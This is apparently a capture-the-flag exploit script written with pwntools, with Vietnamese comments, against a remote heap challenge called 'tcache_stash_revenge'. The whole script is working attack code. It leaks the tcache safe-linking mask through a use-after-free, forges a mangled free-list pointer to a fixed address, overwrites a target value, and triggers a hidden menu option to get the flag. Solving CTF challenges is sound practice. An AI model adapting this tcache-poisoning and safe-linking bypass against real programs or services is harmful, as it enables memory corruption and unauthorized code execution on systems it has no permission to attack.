from pwn import *

def solve():
    p = remote('34.62.69.250', 41052)
    # p = process('./tcache_stash_revenge')

    def create(size, data):
        p.sendlineafter(b'> ', b'1')
        p.sendlineafter(b'size:', str(size).encode())
        if len(data) < size:
            data = data.ljust(size, b'\x00')
        p.sendafter(b'data:', data)

    def edit(idx, size, data):
        p.sendlineafter(b'> ', b'2')
        p.sendlineafter(b'idx:', str(idx).encode())
        p.sendlineafter(b'size:', str(size).encode())
        if len(data) < size:
            data = data.ljust(size, b'\x00')
        p.sendafter(b'data:', data)

    def delete(idx):
        p.sendlineafter(b'> ', b'3')
        p.sendlineafter(b'idx:', str(idx).encode())

    def show(idx):
        p.sendlineafter(b'> ', b'4')
        p.sendlineafter(b'idx:', str(idx).encode())
        
        # Đọc đến khi gặp lại menu
        leak = p.recvuntil(b'1. create', drop=True)
        
        # Loại bỏ các chữ rác như "data:" nếu có
        if b':' in leak:
            leak = leak.split(b':')[-1]
            
        # Xóa dấu xuống dòng \n ở đầu (thường do dư âm phím Enter)
        if leak.startswith(b'\n'):
            leak = leak[1:]
            
        # Xóa dấu xuống dòng \n ở cuối (do hàm puts thường tự thêm vào)
        if leak.endswith(b'\n'):
            leak = leak[:-1]
            
        # SỬA LỖI TẠI ĐÂY: Chỉ lấy đúng 8 byte đầu tiên
        # (Chứa giá trị mask của Tcache), nếu thiếu thì đệm \x00
        mask_bytes = leak[:8].ljust(8, b'\x00')
        
        return u64(mask_bytes)

    log.info("Bước 1: Tạo 2 chunk...")
    create(64, b"A" * 64) # idx 0
    create(64, b"B" * 64) # idx 1

    log.info("Bước 2: Free chunk 1 và leak Tcache Mask")
    # Tcache List lúc này: Head -> Chunk 1
    # Do chunk 1 đứng đầu và trỏ vào NULL, fd của nó chính là (chunk_addr >> 12) ^ 0 = Mask
    delete(1)
    
    mask = show(1)
    log.success(f"Leaked Heap Mask: {hex(mask)}")

    log.info("Bước 3: Tcache Poisoning với Safe-Linking bypass")
    # Đẩy tiếp chunk 0 vào tcache, lúc này Tcache Count = 2 (Head -> 0 -> 1)
    delete(0)

    # Tính toán con trỏ đã được mã hóa
    target_addr = 0x4cbac0
    mangled_ptr = mask ^ target_addr
    log.info(f"Mangled Target Pointer: {hex(mangled_ptr)}")

    # Dùng UAF ghi đè con trỏ đã mã hoá vào fd của chunk 0
    edit(0, 8, p64(mangled_ptr))

    log.info("Bước 4: Pop chunks để ghi đè vào mục tiêu")
    # Malloc lần 1 sẽ lấy chunk 0 ra (count giảm còn 1)
    create(64, b"C" * 64) # idx 2

    # Malloc lần 2 sẽ giải mã fd và trả về chính xác 0x4cbac0!
    target_val = 4919
    create(64, p64(target_val)) # idx 3, ghi giá trị 4919

    log.info("Bước 5: Kích hoạt hàm lấy Flag!")
    p.sendlineafter(b'> ', b'1337')

    p.interactive()

if __name__ == '__main__':
    solve()